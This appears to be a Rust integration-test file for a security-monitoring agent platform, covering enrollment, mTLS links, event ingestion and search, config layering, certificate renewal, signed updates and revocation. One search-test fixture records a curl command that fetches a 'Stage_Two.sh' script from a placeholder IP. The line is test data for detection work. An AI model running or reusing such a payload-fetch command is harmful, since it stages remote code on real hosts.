//! Full agent path over real TLS: enrollment → mTLS AgentLink → ingestion →
//! REST views; identity enforcement, renewal, config layering, updates.

use ilios_core::{Event, EventCategory, MetricSample, ProcessInfo};
use ilios_proto::v1::*;
use ilios_proto::{AgentLinkClient, EnrollmentClient};
use reqwest::StatusCode;
use serde_json::{Value, json};
use tonic::Code;
use tonic::transport::{Certificate, Channel, ClientTlsConfig, Endpoint, Identity};
use uuid::Uuid;

use crate::common::{Client, TestServer, eventually};
use crate::server;

pub const OS: &str = if cfg!(windows) { "windows" } else { "linux" };

pub async fn channel(srv: &TestServer, identity: Option<(&str, &str)>) -> Result<Channel, tonic::transport::Error> {
    let mut tls = ClientTlsConfig::new().ca_certificate(Certificate::from_pem(srv.grpc_ca_pem())).domain_name("localhost");
    if let Some((cert, key)) = identity {
        tls = tls.identity(Identity::from_pem(cert, key));
    }
    Endpoint::from_shared(format!("https://127.0.0.1:{}", srv.grpc.port()))?.tls_config(tls)?.connect().await
}

pub struct EnrolledAgent {
    pub id: Uuid,
    pub cert: String,
    pub key: String,
    pub update_public_key: String,
}

pub fn host_info(hostname: &str) -> Value {
    json!({ "hostname": hostname, "os_family": OS, "os_name": "TestOS", "os_version": "1.0", "kernel": "1.2.3",
            "arch": "x86_64", "ip_addresses": ["10.1.2.3"], "machine_id": "m-1" })
}

/// Create an enrollment token for `system_id` and enroll a new agent with it.
pub async fn enroll(srv: &TestServer, admin: &Client, system_id: &str, hostname: &str) -> EnrolledAgent {
    let (s, t) = admin.post("/enrollment-tokens", json!({ "system_id": system_id, "name": hostname })).await;
    assert_eq!(s, StatusCode::CREATED, "{t}");
    let bundle = ilios_pki::EnrollmentBundle::decode(t["bundle"].as_str().unwrap()).expect("bundle decodes");
    assert_eq!(bundle.ca_fingerprint, srv.state.pki.ca_fingerprint());
    let (key, csr) = ilios_pki::generate_key_and_csr("ilios-agent-pending").unwrap();
    let mut c = EnrollmentClient::new(channel(srv, None).await.unwrap());
    let r = c
        .enroll(EnrollRequest {
            token: bundle.token.clone(),
            csr_pem: csr.clone(),
            host_info_json: serde_json::to_vec(&host_info(hostname)).unwrap(),
            agent_version: "0.1.0".into(),
            agent_name: hostname.into(),
        })
        .await
        .expect("enroll")
        .into_inner();
    // single-use token
    let again = c
        .enroll(EnrollRequest {
            token: bundle.token,
            csr_pem: csr,
            host_info_json: serde_json::to_vec(&host_info(hostname)).unwrap(),
            agent_version: "0.1.0".into(),
            agent_name: hostname.into(),
        })
        .await;
    assert_eq!(again.unwrap_err().code(), Code::Unauthenticated);
    let info = ilios_pki::cert_info_from_pem(&r.certificate_pem).unwrap();
    assert_eq!(info.agent_id.map(|a| a.to_string()), Some(r.agent_id.clone()));
    EnrolledAgent { id: r.agent_id.parse().unwrap(), cert: r.certificate_pem, key: key.to_string(), update_public_key: r.update_public_key }
}

pub async fn link(srv: &TestServer, a: &EnrolledAgent) -> AgentLinkClient<Channel> {
    AgentLinkClient::new(channel(srv, Some((&a.cert, &a.key))).await.expect("mTLS connect"))
}

pub fn hello_json() -> Vec<u8> {
    serde_json::to_vec(&json!({
        "agent_version": "0.1.0",
        "contract_version": ilios_core::CONTRACT_VERSION,
        "host": host_info("web-01"),
        "privilege": "full",
        "privilege_separated": false,
        "modules": [{
            "manifest": {
                "id": "agent.metrics", "name": "Metrics", "version": "1.0.0", "description": "host metrics", "kind": "agent",
                "platforms": [OS],
                "config_schema": { "type": "object", "properties": { "interval_secs": { "type": "integer", "minimum": 1 } }, "additionalProperties": false },
                "default_settings": { "interval_secs": 10 },
                "enabled_by_default": true, "capabilities": ["metrics.cpu"]
            },
            "enabled": true,
            "capabilities": [{ "id": "metrics.cpu", "status": "supported", "mechanism": "procfs" }]
        }]
    }))
    .unwrap()
}

pub fn envelope(ev: &Event) -> EventEnvelope {
    EventEnvelope { id: ev.id.to_string(), event_json: serde_json::to_vec(ev).unwrap() }
}

pub async fn heartbeat(l: &mut AgentLinkClient<Channel>) -> Result<HeartbeatResponse, tonic::Status> {
    let health = serde_json::to_vec(&ilios_core::AgentHealth::default()).unwrap();
    l.heartbeat(HeartbeatRequest { health_json: health, agent_time_unix_ms: chrono::Utc::now().timestamp_millis() })
        .await
        .map(|r| r.into_inner())
}

pub async fn get_config(l: &mut AgentLinkClient<Channel>) -> Value {
    let r = l.get_config(GetConfigRequest { current_version: 0 }).await.unwrap().into_inner();
    let mut v: Value = serde_json::from_slice(&r.config_json).unwrap();
    assert_eq!(v["version"], json!(r.version));
    v["_version"] = json!(r.version);
    v
}

#[tokio::test]
async fn full_agent_path() {
    let Some(srv) = server!() else { return };
    let admin = srv.admin().await;
    let (_, sys) = admin.post("/systems", json!({ "name": "prod" })).await;
    let sid = sys["id"].as_str().unwrap().to_string();
    let (_, sys2) = admin.post("/systems", json!({ "name": "lab" })).await;
    let sid2 = sys2["id"].as_str().unwrap().to_string();

    // AgentLink without a client certificate is refused
    let mut anon = AgentLinkClient::new(channel(&srv, None).await.unwrap());
    let e = anon.hello(HelloRequest { hello_json: hello_json() }).await.unwrap_err();
    assert_eq!(e.code(), Code::Unauthenticated);

    let a = enroll(&srv, &admin, &sid, "web-01").await;
    let mut l = link(&srv, &a).await;
    let hr = l.hello(HelloRequest { hello_json: hello_json() }).await.expect("hello").into_inner();
    assert_eq!(hr.contract_version, ilios_core::CONTRACT_VERSION);
    let v0 = hr.config_version;
    let hb = heartbeat(&mut l).await.unwrap();
    assert!(!hb.renew_certificate && !hb.update_available && !hb.resend_hello);

    // --- ingestion
    let mut e1 = Event::new("linux.process", EventCategory::Process, "process_started");
    e1.message = "bash started".into();
    let mut metric = Event::new("agent.metrics", EventCategory::Metric, "sample");
    metric.metrics = vec![MetricSample { name: "cpu.usage_pct".into(), value: 42.5, unit: "%".into(), ..Default::default() }];
    let mut spoof = Event::new("linux.auth", EventCategory::Authentication, "login_failed");
    spoof.agent_id = Some(Uuid::now_v7());
    spoof.system_id = Some(Uuid::now_v7());
    spoof.host = "evil-host".into();
    let bad_json = EventEnvelope { id: Uuid::now_v7().to_string(), event_json: b"{not json".to_vec() };
    let mut mismatch = envelope(&Event::new("linux.process", EventCategory::Process, "x"));
    mismatch.id = Uuid::now_v7().to_string();
    let batch = EventBatch { seq: 7, events: vec![envelope(&e1), envelope(&metric), envelope(&spoof), envelope(&e1), bad_json, mismatch] };
    let ack = l.send_events(batch.clone()).await.expect("send").into_inner();
    assert_eq!((ack.seq, ack.accepted, ack.duplicates, ack.rejected.len()), (7, 3, 1, 2), "{ack:?}");
    // resending the same batch is idempotent
    let ack2 = l.send_events(batch).await.unwrap().into_inner();
    assert_eq!((ack2.accepted, ack2.duplicates, ack2.rejected.len()), (0, 4, 2), "{ack2:?}");

    let aid = a.id.to_string();
    let (s, evs) = admin.get(&format!("/events?agent_id={aid}&os={OS}")).await;
    assert_eq!(s, StatusCode::OK, "{evs}");
    let items = evs["items"].as_array().unwrap();
    assert_eq!(items.len(), 2, "metric events go to metric_samples only: {evs}");
    let sp = items.iter().find(|i| i["action"] == "login_failed").unwrap();
    assert_eq!(sp["agent_id"], json!(aid), "identity comes from the certificate, not the payload");
    assert_eq!(sp["system_id"], json!(sid));
    assert_eq!(sp["host"], "web-01");
    assert_eq!(sp["data"]["agent_id"], json!(aid), "full event document in data");
    assert!(evs.get("next_cursor").is_some());
    // keyset pagination
    let (_, p1) = admin.get(&format!("/events?agent_id={aid}&limit=1")).await;
    let cur = p1["next_cursor"].as_str().unwrap().to_string();
    let (_, p2) = admin.get(&format!("/events?agent_id={aid}&limit=1&cursor={cur}")).await;
    assert_eq!(p2["items"].as_array().unwrap().len(), 1);
    assert_ne!(p1["items"][0]["id"], p2["items"][0]["id"]);
    assert!(p2["next_cursor"].is_null());
    let (s, one) = admin.get(&format!("/events/{}", e1.id)).await;
    assert_eq!((s, one["message"].clone()), (StatusCode::OK, json!("bash started")));
    let (_, top) = admin.get("/events/top?field=action&range=1h").await;
    assert!(top.as_array().unwrap().iter().any(|t| t["value"] == "process_started" && t["count"] == json!(1)), "{top}");
    let (_, hist) = admin.get("/events/histogram?range=1h&bucket=5m").await;
    let total: i64 =
        hist["series"].as_array().unwrap().iter().flat_map(|s| s["values"].as_array().unwrap().clone()).map(|v| v.as_i64().unwrap()).sum();
    assert_eq!(total, 2, "{hist}");
    let (_, m) = admin.get(&format!("/agents/{aid}/metrics?names=cpu.usage_pct&range=1h&bucket=60")).await;
    let series = m["series"].as_array().unwrap();
    assert_eq!(series.len(), 1, "{m}");
    assert_eq!(series[0]["points"][0][1], json!(42.5));
    let (_, ov) = admin.get("/dashboard/overview?range=1h").await;
    assert_eq!(ov["events"]["total"], json!(2), "{ov}");
    assert_eq!(ov["agents"]["online"], json!(1), "{ov}");

    let (_, ag) = admin.get(&format!("/agents/{aid}")).await;
    assert_eq!((ag["online"].clone(), ag["system_name"].clone()), (json!(true), json!("prod")));
    assert_eq!(ag["modules"][0]["manifest"]["id"], "agent.metrics");
    assert_eq!(ag["certificates"].as_array().unwrap().len(), 1);
    let (_, cat) = admin.get("/module-catalog").await;
    assert_eq!(cat["items"][0]["agents_reporting"], json!(1), "{cat}");

    // --- configuration layering
    let (s, b) = admin
        .put(
            "/module-configs",
            json!({ "scope_type": "global", "module_id": "agent.metrics", "enabled": true, "settings": { "interval_secs": 0 } }),
        )
        .await;
    assert_eq!(s, StatusCode::UNPROCESSABLE_ENTITY, "schema violation: {b}");
    assert!(b["error"]["details"]["fields"]["settings"].is_string(), "{b}");
    let (s, b) = admin
        .put(
            "/module-configs",
            json!({ "scope_type": "global", "module_id": "agent.metrics", "enabled": true, "settings": { "interval_secs": 5 } }),
        )
        .await;
    assert_eq!(s, StatusCode::OK, "{b}");
    assert_eq!(b["validated"], json!(true));
    let hb = heartbeat(&mut l).await.unwrap();
    assert!(hb.config_version > v0, "config_version bumped");
    let cfg = get_config(&mut l).await;
    assert_eq!(cfg["modules"]["agent.metrics"]["settings"]["interval_secs"], json!(5));
    let (s, _) = admin.put("/module-configs", json!({ "scope_type": "system", "scope_id": sid, "module_id": "agent.metrics", "enabled": true, "settings": { "interval_secs": 7 } })).await;
    assert_eq!(s, StatusCode::OK);
    let (s, _) =
        admin.put("/agent-policies", json!({ "scope_type": "agent", "scope_id": aid, "policy": { "heartbeat_interval_secs": 15 } })).await;
    assert_eq!(s, StatusCode::OK);
    let (s, b) = admin.put("/agent-policies", json!({ "scope_type": "global", "policy": { "heartbeat_interval_secs": 0 } })).await;
    assert_eq!(s, StatusCode::UNPROCESSABLE_ENTITY, "{b}");
    let cfg2 = get_config(&mut l).await;
    assert_eq!(cfg2["modules"]["agent.metrics"]["settings"]["interval_secs"], json!(7));
    assert_eq!(cfg2["heartbeat_interval_secs"], json!(15));
    assert!(cfg2["_version"].as_i64() > cfg["_version"].as_i64());
    let (_, eff) = admin.get(&format!("/agents/{aid}/config")).await;
    assert_eq!(eff["source_scope"]["agent.metrics"], "system", "{eff}");
    // a change for another system does not bump this agent
    let before = get_config(&mut l).await["_version"].clone();
    admin.put("/module-configs", json!({ "scope_type": "system", "scope_id": sid2, "module_id": "agent.metrics", "enabled": false })).await;
    assert_eq!(get_config(&mut l).await["_version"], before);

    // --- certificate renewal
    let (key2, csr2) = ilios_pki::generate_key_and_csr("renew").unwrap();
    let rr = l.renew_certificate(RenewCertificateRequest { csr_pem: csr2 }).await.expect("renew").into_inner();
    let a2 = EnrolledAgent { id: a.id, cert: rr.certificate_pem, key: key2.to_string(), update_public_key: a.update_public_key.clone() };
    let mut l2 = link(&srv, &a2).await;
    heartbeat(&mut l2).await.expect("renewed certificate works");
    let (_, ag) = admin.get(&format!("/agents/{aid}")).await;
    assert_eq!(ag["certificates"].as_array().unwrap().len(), 2);

    // --- signed updates
    let payload: Vec<u8> = (0..700_000u32).map(|i| (i % 251) as u8).collect();
    let form = reqwest::multipart::Form::new()
        .text("version", "9.9.9")
        .text("os", OS)
        .text("arch", "x86_64")
        .text("package", "binary")
        .text("release_notes", "test build")
        .part("file", reqwest::multipart::Part::bytes(payload.clone()).file_name("ilios-agent"));
    let (s, up, _) = admin.send(admin.request(reqwest::Method::POST, "/agent-updates").multipart(form)).await;
    assert_eq!(s, StatusCode::CREATED, "{up}");
    let hb = heartbeat(&mut l2).await.unwrap();
    assert!(hb.update_available);
    let chk = l2
        .check_update(UpdateCheckRequest {
            current_version: "0.1.0".into(),
            os: "ignored".into(),
            arch: "x86_64".into(),
            package: "binary".into(),
        })
        .await
        .unwrap()
        .into_inner();
    assert!(chk.available && chk.version == "9.9.9" && chk.size_bytes == payload.len() as u64, "{chk:?}");
    let none = l2
        .check_update(UpdateCheckRequest {
            current_version: "9.9.9".into(),
            os: String::new(),
            arch: "x86_64".into(),
            package: "binary".into(),
        })
        .await
        .unwrap()
        .into_inner();
    assert!(!none.available);
    // packages only for agents that survive their installation
    let pkg = if cfg!(windows) { "msi" } else { "deb" };
    let form = reqwest::multipart::Form::new()
        .text("version", "9.9.9")
        .text("os", OS)
        .text("arch", "x86_64")
        .text("package", pkg)
        .part("file", reqwest::multipart::Part::bytes(b"package".to_vec()).file_name("agent.pkg"));
    let (s, up, _) = admin.send(admin.request(reqwest::Method::POST, "/agent-updates").multipart(form)).await;
    assert_eq!(s, StatusCode::CREATED, "{up}");
    for (current, package, offered) in [("0.1.3", pkg, false), ("0.1.4", pkg, true), ("0.1.3", "binary", true)] {
        let request =
            UpdateCheckRequest { current_version: current.into(), os: String::new(), arch: "x86_64".into(), package: package.into() };
        assert_eq!(l2.check_update(request).await.unwrap().into_inner().available, offered, "{current} {package}");
    }
    let mut stream =
        l2.download_update(UpdateDownloadRequest { artifact_id: chk.artifact_id.clone(), offset: 0 }).await.unwrap().into_inner();
    let mut got = Vec::new();
    while let Some(c) = stream.message().await.unwrap() {
        assert_eq!(c.offset as usize, got.len());
        got.extend_from_slice(&c.data);
    }
    assert_eq!(got, payload);
    let digest = ilios_pki::sha256_hex(&got);
    assert_eq!(digest, chk.sha256);
    let mut d = [0u8; 32];
    hex::decode_to_slice(&digest, &mut d).unwrap();
    ilios_pki::signing::verify_digest(&a.update_public_key, ilios_pki::signing::Context::AgentUpdate, &d, &chk.signature)
        .expect("signature verifies");
    assert!(
        ilios_pki::signing::verify_digest(&a.update_public_key, ilios_pki::signing::Context::PluginPackage, &d, &chk.signature).is_err()
    );
    let mut resume =
        l2.download_update(UpdateDownloadRequest { artifact_id: chk.artifact_id, offset: 600_000 }).await.unwrap().into_inner();
    let first = resume.message().await.unwrap().unwrap();
    assert_eq!(first.offset, 600_000);

    // --- identity enforcement: disabled, revoked, foreign CA
    let (s, _) = admin.delete(&format!("/systems/{sid}")).await;
    assert_eq!(s, StatusCode::CONFLICT, "system with agents cannot be deleted");
    admin.post(&format!("/agents/{aid}/disable"), json!({})).await;
    assert_eq!(heartbeat(&mut l2).await.unwrap_err().code(), Code::PermissionDenied);
    admin.post(&format!("/agents/{aid}/enable"), json!({})).await;
    heartbeat(&mut l2).await.expect("re-enabled");
    assert_eq!(admin.delete(&format!("/agents/{aid}")).await.0, StatusCode::CONFLICT, "only revoked agents can be deleted");
    admin.post(&format!("/agents/{aid}/revoke"), json!({})).await;
    assert_eq!(heartbeat(&mut l2).await.unwrap_err().code(), Code::PermissionDenied);
    let mut l1 = link(&srv, &a).await;
    assert!(heartbeat(&mut l1).await.is_err(), "old certificate revoked too");

    let foreign = ilios_pki::CertificateAuthority::generate("foreign", 30).unwrap();
    let (fkey, fcsr) = ilios_pki::generate_key_and_csr("x").unwrap();
    let fcert = foreign.issue_agent_cert(a.id, &fcsr, 30).unwrap();
    let refused = match channel(&srv, Some((&fcert.cert_pem, &fkey))).await {
        Err(_) => true,
        Ok(ch) => AgentLinkClient::new(ch).hello(HelloRequest { hello_json: hello_json() }).await.is_err(),
    };
    assert!(refused, "certificates from a foreign CA are refused");

    assert_eq!(admin.delete(&format!("/agents/{aid}")).await.0, StatusCode::NO_CONTENT);
    // audit trail
    let actions: Vec<String> = sqlx::query_scalar("SELECT DISTINCT action FROM audit_log").fetch_all(&srv.state.db).await.unwrap();
    for x in ["agent.enroll", "agent.certificate_renew", "agent_update.publish", "agent.revoke", "module_config.upsert"] {
        assert!(actions.iter().any(|a| a == x), "missing {x}: {actions:?}");
    }
    srv.stop().await;
}

/// A computer that enrolls anew retires its previous identity (`AgentLink.Retire`):
/// the old agent is revoked with a reason that names its successor, and an agent
/// can retire only itself, only for a fresh agent of its own system.
#[tokio::test]
async fn re_enrollment_retires_the_previous_agent() {
    let Some(srv) = server!() else { return };
    let admin = srv.admin().await;
    let (_, sys) = admin.post("/systems", json!({ "name": "prod" })).await;
    let sid = sys["id"].as_str().unwrap().to_string();
    let (_, sys2) = admin.post("/systems", json!({ "name": "lab" })).await;
    let sid2 = sys2["id"].as_str().unwrap().to_string();

    let old = enroll(&srv, &admin, &sid, "web-01").await;
    let new = enroll(&srv, &admin, &sid, "web-01").await;
    let elsewhere = enroll(&srv, &admin, &sid2, "lab-01").await;
    let mut l = link(&srv, &old).await;
    l.hello(HelloRequest { hello_json: hello_json() }).await.expect("old identity works");

    // Refused: no client certificate, itself, an unknown agent, an agent of another system, a stale enrollment.
    let mut anon = AgentLinkClient::new(channel(&srv, None).await.unwrap());
    assert_eq!(anon.retire(RetireRequest { replaced_by: new.id.to_string() }).await.unwrap_err().code(), Code::Unauthenticated);
    assert_eq!(l.retire(RetireRequest { replaced_by: "nonsense".into() }).await.unwrap_err().code(), Code::InvalidArgument);
    assert_eq!(l.retire(RetireRequest { replaced_by: old.id.to_string() }).await.unwrap_err().code(), Code::InvalidArgument);
    for other in [Uuid::now_v7(), elsewhere.id] {
        assert_eq!(l.retire(RetireRequest { replaced_by: other.to_string() }).await.unwrap_err().code(), Code::FailedPrecondition);
    }
    sqlx::query("UPDATE agents SET enrolled_at = now() - interval '1 hour' WHERE id = $1")
        .bind(new.id)
        .execute(&srv.state.db)
        .await
        .unwrap();
    assert_eq!(l.retire(RetireRequest { replaced_by: new.id.to_string() }).await.unwrap_err().code(), Code::FailedPrecondition);
    sqlx::query("UPDATE agents SET enrolled_at = now() WHERE id = $1").bind(new.id).execute(&srv.state.db).await.unwrap();
    let (_, still) = admin.get(&format!("/agents/{}", old.id)).await;
    assert_eq!(still["status"], "active", "refused calls change nothing");

    // Accepted: the old agent is revoked, its certificate says why, the successor is untouched.
    l.retire(RetireRequest { replaced_by: new.id.to_string() }).await.expect("retire");
    let (_, gone) = admin.get(&format!("/agents/{}", old.id)).await;
    assert_eq!(gone["status"], "revoked");
    let reason = gone["certificates"][0]["revoke_reason"].as_str().unwrap_or_default().to_string();
    assert!(reason.contains(&new.id.to_string()), "{reason}");
    let (_, successor) = admin.get(&format!("/agents/{}", new.id)).await;
    assert_eq!(successor["status"], "active");
    link(&srv, &new).await.hello(HelloRequest { hello_json: hello_json() }).await.expect("the successor works");

    // The retired identity is finished: no call, no second retire.
    assert_eq!(l.hello(HelloRequest { hello_json: hello_json() }).await.unwrap_err().code(), Code::PermissionDenied);
    assert_eq!(l.retire(RetireRequest { replaced_by: new.id.to_string() }).await.unwrap_err().code(), Code::PermissionDenied);
    // It can be deleted like any revoked agent, and the change is in the audit trail.
    assert_eq!(admin.delete(&format!("/agents/{}", old.id)).await.0, StatusCode::NO_CONTENT);
    let details: Value =
        sqlx::query_scalar("SELECT details FROM audit_log WHERE action = 'agent.replace'").fetch_one(&srv.state.db).await.unwrap();
    assert_eq!(details["replaced_by"], new.id.to_string());
    srv.stop().await;
}

/// `q` on the event filters also matches the process command line (projected column
/// `process_cmdline`), including rows stored before that column existed.
#[tokio::test]
async fn events_search_matches_the_command_line() {
    let Some(srv) = server!() else { return };
    let admin = srv.admin().await;
    let (_, sys) = admin.post("/systems", json!({ "name": "prod" })).await;
    let a = enroll(&srv, &admin, sys["id"].as_str().unwrap(), "web-01").await;
    let mut l = link(&srv, &a).await;
    l.hello(HelloRequest { hello_json: hello_json() }).await.expect("hello");

    let started = |name: &str, cmdline: Option<&str>| {
        let mut e = Event::new("linux.process", EventCategory::Process, "process_started");
        e.message = format!("{name} started");
        e.process =
            Some(ProcessInfo { pid: Some(4242), name: Some(name.into()), cmdline: cmdline.map(String::from), ..Default::default() });
        e
    };
    const CURL: &str = "/usr/bin/curl -fsSL http://203.0.113.9/Stage_Two.sh --retry 3";
    let curl = started("curl", Some(CURL));
    let echo = started("bash", Some("bash -c 'echo 100%_done'"));
    let bare = started("sshd", None);
    let mut file = Event::new("linux.file", EventCategory::File, "file_modified");
    file.message = "configuration changed".into();
    let batch = EventBatch { seq: 1, events: [&curl, &echo, &bare, &file].into_iter().map(envelope).collect() };
    assert_eq!(l.send_events(batch).await.expect("send").into_inner().accepted, 4);
    let stored: Vec<Option<String>> =
        sqlx::query_scalar("SELECT process_cmdline FROM events ORDER BY process_cmdline COLLATE \"C\" NULLS LAST")
            .fetch_all(&srv.state.db)
            .await
            .unwrap();
    assert_eq!(stored, vec![Some(CURL.to_string()), Some("bash -c 'echo 100%_done'".to_string()), None, None]);

    // ids of the events a query returns, sorted
    let found = |query: &'static str| {
        let admin = &admin;
        async move {
            let (s, b) = admin.get(&format!("/events?range=1h&{query}")).await;
            assert_eq!(s, StatusCode::OK, "{query}: {b}");
            let mut ids: Vec<String> = b["items"].as_array().unwrap().iter().map(|i| i["id"].as_str().unwrap().to_string()).collect();
            ids.sort();
            ids
        }
    };
    let ids = |evs: &[&Event]| {
        let mut v: Vec<String> = evs.iter().map(|e| e.id.to_string()).collect();
        v.sort();
        v
    };
    for round in ["projected column", "rows stored before the column existed"] {
        // a fragment of the command line, in any case; neither the message nor the process name holds it
        assert_eq!(found("q=stage_two").await, ids(&[&curl]), "{round}");
        assert_eq!(found("category=process&q=--retry%203").await, ids(&[&curl]), "{round}");
        // LIKE wildcards in the search text are literal
        assert_eq!(found("q=100%25_done").await, ids(&[&echo]), "{round}");
        assert_eq!(found("q=1_0%25").await, ids(&[]), "{round}");
        // the fields searched before still match, and an event matching in two fields comes once
        assert_eq!(found("q=curl").await, ids(&[&curl]), "{round}");
        assert_eq!(found("q=started").await, ids(&[&curl, &echo, &bare]), "{round}");
        assert_eq!(found("q=configuration").await, ids(&[&file]), "{round}");
        // the other event views share the filter
        let (_, top) = admin.get("/events/top?field=process_name&range=1h&q=stage_two").await;
        assert_eq!(top, json!([{ "value": "curl", "count": 1 }]), "{round}");
        let (_, hist) = admin.get("/events/histogram?range=1h&group_by=none&q=echo").await;
        let n: i64 = hist["series"][0]["values"].as_array().unwrap().iter().map(|v| v.as_i64().unwrap()).sum();
        assert_eq!(n, 1, "{round}: {hist}");
        // second round: as after an upgrade, the column is empty and the command line is only in `data`
        sqlx::query("UPDATE events SET process_cmdline = NULL").execute(&srv.state.db).await.unwrap();
    }
    srv.stop().await;
}

/// `GET /module-catalog` says, per module and OS, how many agents' reports read as working, limited,
/// needing attention, not available or switched off (the rule of `agents::module_health`), so a client
/// needs no agent's own report for the health line of a large fleet.
#[tokio::test]
async fn module_catalog_health_summary() {
    let Some(srv) = server!() else { return };
    let admin = srv.admin().await;
    let viewer = srv.user(&admin, "vera", "viewer").await;
    let (_, sys) = admin.post("/systems", json!({ "name": "prod" })).await;
    let sid = sys["id"].as_str().unwrap().to_string();

    let cap = |id: &str, status: &str, detail: &str, privileged: bool| json!({ "id": id, "status": status, "mechanism": "", "detail": detail, "requires_privilege": privileged });
    let report = |id: &str, enabled: bool, caps: Vec<Value>, health: Value| {
        json!({
            "manifest": { "id": id, "name": id, "version": "1.0.0", "description": "test module", "kind": "agent", "platforms": [OS],
                          "config_schema": { "type": "object" }, "default_settings": {}, "enabled_by_default": true, "capabilities": [] },
            "enabled": enabled, "capabilities": caps, "health": health,
        })
    };
    let healthy = || json!({ "state": "healthy" });
    let app = || cap("eventlog.channel:Application", "supported", "", false);
    let denied = "ERROR_ACCESS_DENIED: the channel ACL does not allow this account to read it";
    // five hosts report the same module, each reading differently; the last also has a module that cannot work on its OS
    let fleet: Vec<(&str, Value)> = vec![
        (
            "working",
            json!([report("agent.eventlog", true, vec![app(), cap("eventlog.channel:Security", "supported", "", false)], healthy())]),
        ),
        (
            "limited",
            json!([report(
                "agent.eventlog",
                true,
                vec![app(), cap("eventlog.channel:Sysmon", "unavailable", "Sysmon is not installed (channel not found)", false)],
                healthy()
            )]),
        ),
        (
            "denied",
            json!([report("agent.eventlog", true, vec![app(), cap("eventlog.channel:Security", "unavailable", denied, true)], healthy())]),
        ),
        ("degraded", json!([report("agent.eventlog", true, vec![app()], json!({ "state": "degraded", "detail": "subscription lost" }))])),
        (
            "off",
            json!([
                report(
                    "agent.eventlog",
                    false,
                    vec![cap("eventlog.channel:Security", "unavailable", denied, true)],
                    json!({ "state": "disabled" })
                ),
                report("agent.metrics", true, vec![cap("metrics.load", "unavailable", "Windows has no load average", false)], healthy()),
            ]),
        ),
    ];
    let mut ids = std::collections::HashMap::new();
    for (name, modules) in &fleet {
        let a = enroll(&srv, &admin, &sid, name).await;
        let hello = json!({ "agent_version": "0.1.0", "contract_version": ilios_core::CONTRACT_VERSION, "host": host_info(name),
                            "privilege": "full", "privilege_separated": false, "modules": modules });
        link(&srv, &a).await.hello(HelloRequest { hello_json: serde_json::to_vec(&hello).unwrap() }).await.expect("hello");
        ids.insert(*name, a.id);
    }

    let entry = |cat: &Value, id: &str| cat["items"].as_array().unwrap().iter().find(|e| e["manifest"]["id"] == id).cloned().unwrap();
    let (s, cat) = viewer.get("/module-catalog").await;
    assert_eq!((s, cat["total"].clone()), (StatusCode::OK, json!(2)), "{cat}");
    let log = entry(&cat, "agent.eventlog");
    assert_eq!(log["agents_reporting"], json!(5), "{log}");
    assert_eq!(
        log["health_summary"],
        json!({ OS: { "agents": 5, "off": 1, "working": 1, "limited": 1, "needs_attention": 2, "not_available": 0 } }),
        "{log}"
    );
    // the per-capability counts are still there, and cannot tell the two unavailable Security logs apart
    assert_eq!(log["capability_summary"][OS]["eventlog.channel:Application"], json!({ "supported": 4 }), "{log}");
    assert_eq!(log["capability_summary"][OS]["eventlog.channel:Security"], json!({ "supported": 1, "unavailable": 2 }), "{log}");
    assert_eq!(
        entry(&cat, "agent.metrics")["health_summary"],
        json!({ OS: { "agents": 1, "off": 0, "working": 0, "limited": 0, "needs_attention": 0, "not_available": 1 } })
    );

    // the OS filter applies to the counts; a revoked agent no longer counts
    let other = if OS == "windows" { "linux" } else { "windows" };
    let (_, none) = admin.get(&format!("/module-catalog?os={other}")).await;
    assert_eq!(none["total"], json!(0), "{none}");
    let (_, same) = admin.get(&format!("/module-catalog?os={OS}")).await;
    assert_eq!(entry(&same, "agent.eventlog")["health_summary"], log["health_summary"]);
    let (s, _) = admin.post(&format!("/agents/{}/revoke", ids["denied"]), json!({})).await;
    assert_eq!(s, StatusCode::OK);
    let (_, cat) = admin.get("/module-catalog").await;
    assert_eq!(
        entry(&cat, "agent.eventlog")["health_summary"][OS],
        json!({ "agents": 4, "off": 1, "working": 1, "limited": 1, "needs_attention": 1, "not_available": 0 })
    );
    srv.stop().await;
}

#[tokio::test]
async fn liveness_goes_offline() {
    let Some(srv) = server!() else { return };
    let admin = srv.admin().await;
    let (s, _) = admin.put("/settings/agents.offline_after_secs", json!({ "value": 1 })).await;
    assert_eq!(s, StatusCode::OK);
    let (_, sys) = admin.post("/systems", json!({ "name": "prod" })).await;
    let a = enroll(&srv, &admin, sys["id"].as_str().unwrap(), "db-01").await;
    let mut rx = srv.state.bus.subscribe();
    let mut l = link(&srv, &a).await;
    l.hello(HelloRequest { hello_json: hello_json() }).await.unwrap();
    let aid = a.id.to_string();
    eventually(|| {
        let admin = &admin;
        let aid = aid.clone();
        async move { (admin.get(&format!("/agents/{aid}")).await.1["online"] == json!(false)).then_some(()) }
    })
    .await;
    let mut saw = false;
    while let Ok(ev) = tokio::time::timeout(std::time::Duration::from_secs(10), rx.recv()).await {
        if matches!(ev, Ok(ilios_server::bus::DomainEvent::AgentOffline { .. })) {
            saw = true;
            break;
        }
    }
    assert!(saw, "AgentOffline published");
    srv.stop().await;
}
